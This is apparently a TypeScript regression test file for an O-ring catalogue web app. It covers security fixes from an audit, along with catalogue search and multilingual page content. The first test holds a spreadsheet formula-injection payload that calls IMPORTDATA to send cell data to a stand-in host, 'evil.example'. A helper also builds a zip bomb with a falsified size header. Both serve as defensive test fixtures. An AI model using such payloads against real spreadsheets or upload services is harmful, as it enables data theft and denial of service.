// 2026-11-01 보안 점검에서 막은 구멍들 — 다시 열리지 않게.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { deflateRawSync } from 'node:zlib';
import ExcelJS from 'exceljs';
import { cellSafe, sheetSafe } from '../lib/sheetSafe';
import { assertSafeZip, xlsxToText } from '../lib/ai/xlsx';
import { clientIp } from '../lib/ratelimit';

test('시트 수식 주입: = + - @ 로 시작하는 값은 글자로', () => {
  const attack = '=IMPORTDATA("https://evil.example/?d="&TEXTJOIN(",",1,F2:F500))';
  assert.equal(cellSafe(attack), `'${attack}`);
  assert.equal(cellSafe('+82 10 1234 5678'), "'+82 10 1234 5678");
  assert.equal(cellSafe('@SUM(A1)'), "'@SUM(A1)");
  assert.equal(cellSafe('Jane Buyer'), 'Jane Buyer');
  const t = sheetSafe({ form: { name: '=1+1', email: 'a@b.com' }, context: { query: '-2+3' }, n: 5 });
  assert.deepEqual(t, { form: { name: "'=1+1", email: 'a@b.com' }, context: { query: "'-2+3" }, n: 5 });
});

/** 항목 1개짜리 zip (deflate) */
function zipOne(name: string, content: Buffer): Buffer {
  const comp = deflateRawSync(content);
  const nameBuf = Buffer.from(name);
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4); local.writeUInt16LE(8, 8);
  local.writeUInt32LE(comp.length, 18); local.writeUInt32LE(1, 22); // 압축 해제 크기를 1바이트로 거짓 표기
  local.writeUInt16LE(nameBuf.length, 26);
  const cd = Buffer.alloc(46);
  cd.writeUInt32LE(0x02014b50, 0); cd.writeUInt16LE(20, 4); cd.writeUInt16LE(20, 6); cd.writeUInt16LE(8, 10);
  cd.writeUInt32LE(comp.length, 20); cd.writeUInt32LE(1, 24); cd.writeUInt16LE(nameBuf.length, 28); cd.writeUInt32LE(0, 42);
  const cdStart = 30 + nameBuf.length + comp.length;
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(1, 8); eocd.writeUInt16LE(1, 10);
  eocd.writeUInt32LE(46 + nameBuf.length, 12); eocd.writeUInt32LE(cdStart, 16);
  return Buffer.concat([local, nameBuf, comp, cd, nameBuf, eocd]);
}

test('엑셀 zip bomb: 크기를 속여도 풀기 전에 거절', () => {
  const bomb = zipOne('xl/worksheets/sheet1.xml', Buffer.alloc(80 * 1024 * 1024)); // 80MB → 약 80KB로 압축
  assert.ok(bomb.length < 200_000);
  assert.throws(() => assertSafeZip(bomb), /unsafe zip/);
  assert.doesNotThrow(() => assertSafeZip(zipOne('a.txt', Buffer.from('hello'))));
  assert.throws(() => assertSafeZip(Buffer.from('not a zip at all, just text padding......')), /unsafe zip/);
});

test('정상 엑셀 발주서는 그대로 읽힌다', async () => {
  const wb = new ExcelJS.Workbook();
  const ws = wb.addWorksheet('PO');
  ws.addRow(['Part', 'Material', 'Qty']);
  ws.addRow(['P22', 'NBR', 100]);
  const b64 = Buffer.from(await wb.xlsx.writeBuffer()).toString('base64');
  const text = await xlsxToText(b64);
  assert.match(text, /P22, NBR, 100/);
});

test('요청 한도 IP: X-Forwarded-For 첫 값으로 위장해도 프록시 헤더를 쓴다', () => {
  const req = (h: Record<string, string>) => new Request('http://x/', { headers: h });
  assert.equal(clientIp(req({ 'x-forwarded-for': '1.1.1.1, 9.9.9.9', 'x-real-ip': '9.9.9.9' })), '9.9.9.9');
  assert.equal(clientIp(req({ 'x-vercel-forwarded-for': '8.8.8.8', 'x-forwarded-for': '1.1.1.1' })), '8.8.8.8');
  // 프록시 헤더가 없으면 XFF의 마지막(가장 가까운 프록시가 붙인) 값
  assert.equal(clientIp(req({ 'x-forwarded-for': '1.1.1.1, 7.7.7.7' })), '7.7.7.7');
});

test('접수 채널: 비밀값 없이 주소만 있으면 미설정', async () => {
  const { ticketChannel } = await import('../lib/notify');
  process.env.TICKET_WEBHOOK_URL = 'https://script.google.com/macros/s/x/exec';
  delete process.env.TICKET_WEBHOOK_SECRET;
  assert.equal(ticketChannel(), null);
  process.env.TICKET_WEBHOOK_SECRET = 'a'.repeat(32);
  assert.equal(ticketChannel(), 'https://script.google.com/macros/s/x/exec');
});

test('치수 검색 — 표준 공차 안이면 exact (내경 21.7 × 두께 2.4 → P22)', async () => {
  const { search } = await import('../lib/catalog/search');
  const r = search({ id_mm: 21.7, w_mm: 2.4 });
  assert.equal(r.exact[0]?.key, 'P22');
  assert.equal(search({ id_mm: 77.3, w_mm: 6.4 }).exact.length, 0); // 비표준은 여전히 exact 없음
});

test('규격 페이지 — AS568 전체, 숫자는 카탈로그·계산에서', async () => {
  const { specPageRecords, specView, bySlug } = await import('../lib/specPage');
  const recs = specPageRecords();
  assert.ok(recs.length >= 1080); // 카탈로그 전 규격 (AS568·ISO·JIS·S 계열·미터)
  const v = specView(bySlug('as568-214')!);
  assert.equal(v.id, '24.99');
  assert.equal(v.cs, '3.53');
  assert.equal(v.od, '32.05');
  assert.equal(v.idIn, '0.984');
  assert.equal(v.compounds.length, 8);
  assert.ok(v.xref.some(x => x.size === '25×3.55' && x.tag === 'same'));
  // 가격·납기 숫자가 끼어들지 않게
  assert.doesNotMatch(JSON.stringify(v), /\$|USD|lead time \d|days?\b/i);
});

test('규격 페이지 18개 언어 — 문구 빠짐 없음, 한국어는 «두께»', async () => {
  const { SPEC_T } = await import('../lib/specI18n');
  const { specView, bySlug, specPath } = await import('../lib/specPage');
  const { LANGS } = await import('../lib/i18n');
  for (const l of LANGS) {
    const t = SPEC_T[l];
    assert.ok(t && t.oring && t.quote('X') && t.faq(1, 8, 'EXW').length === 3, l);
  }
  assert.match(SPEC_T.ko.dim.cs, /두께/);
  assert.doesNotMatch(JSON.stringify(Object.values(SPEC_T.ko).map(v => (typeof v === 'function' ? v('A', 'B', 'C') : v))), /선경/);
  const r = bySlug('jis-p22')!;
  assert.equal(specView(r, 'de').name, 'JIS P22');
  assert.equal(specPath(r, 'ja'), '/ja/o-ring/jis-p22');
  assert.equal(specPath(r), '/o-ring/jis-p22');
  assert.ok(specView(bySlug('s18')!, 'en').verifyNote); // 참고치(verified=false)는 주문 전 확인 안내
});

test('홈 FAQ 18개 언어 — 7문항, 가격·납기 숫자 없음', async () => {
  const { FAQ_T } = await import('../lib/faqI18n');
  const { LANGS } = await import('../lib/i18n');
  for (const l of LANGS) {
    const items = FAQ_T[l].items({ moq: 1, n: 8, mats: 'NBR, FKM', inc: 'EXW', days: 7 });
    assert.equal(items.length, 7, l);
    assert.doesNotMatch(JSON.stringify(items), /\$|USD|€|₩|FLUVION|금형|mold/i, l);
  }
});

test('가이드 허브 18개 언어 — 영어와 같은 구조·자리표시자, 한국어 «두께», 금지어 없음', async () => {
  const { hubT } = await import('../lib/hub');
  const { en } = await import('../lib/hub/en');
  const { LANGS } = await import('../lib/i18n');
  const shape = (v: unknown, path = ''): string[] =>
    Array.isArray(v) ? [`${path}[${v.length}]`, ...v.flatMap((x, i) => shape(x, `${path}.${i}`))]
      : v && typeof v === 'object' ? Object.keys(v).sort().flatMap(k => shape((v as Record<string, unknown>)[k], `${path}.${k}`))
        : [path];
  const holders = (v: unknown): string[] => (JSON.stringify(v).match(/\{(code|moq|n|temp|cs|medium|first|best|others|avoid|as|iso|count)\}/g) ?? []).sort();
  const enShape = shape(en).join('|');
  for (const l of LANGS) {
    const t = hubT(l);
    if (l !== 'en') assert.notEqual(t, en, `${l}: 번역 파일이 연결되지 않음`);
    assert.equal(shape(t).join('|'), enShape, `${l}: 구조 불일치`);
    assert.deepEqual(holders(t), holders(en), `${l}: 자리표시자 불일치`);
    assert.doesNotMatch(JSON.stringify(t), /FLUVION|\$\s?\d|\bUSD\b|€\s?\d/i, l);
  }
  assert.doesNotMatch(JSON.stringify(hubT('ko')), /선경/);
});
